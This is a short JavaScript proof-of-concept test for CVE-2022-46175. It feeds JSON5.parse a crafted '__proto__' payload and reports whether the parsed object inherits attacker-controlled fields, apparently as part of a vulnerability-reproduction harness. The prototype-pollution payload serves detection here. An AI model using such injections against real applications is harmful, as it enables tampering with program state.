// CVE-2022-46175: JSON5.parse assigned a "__proto__" key through ordinary property
// assignment, so the parsed object silently inherited attacker-controlled fields.
// Triggered = the parsed object answers through the prototype chain instead of
// carrying "__proto__" as an own key.
const path = require("path");
const root = process.env.ATHAR_TARGET;
// ATHAR_ENTRY lets the variant engine point the same payload at a candidate module.
const entry = process.env.ATHAR_ENTRY || null;
void entry;
const JSON5 = require(path.resolve(root, process.env.ATHAR_ENTRY || "lib/index.js"));

const obj = JSON5.parse('{"__proto__": {"atharInherited": "yes"}}');
const inherited = obj.atharInherited === "yes";
const own = Object.prototype.hasOwnProperty.call(obj, "__proto__");
const triggered = inherited && !own;

process.stdout.write(JSON.stringify({
  triggered,
  detail: triggered
    ? "parsed object inherited __proto__ payload (no own __proto__ key)"
    : `__proto__ handled as an own key (inherited=${inherited}, own=${own})`,
}) + "\n");
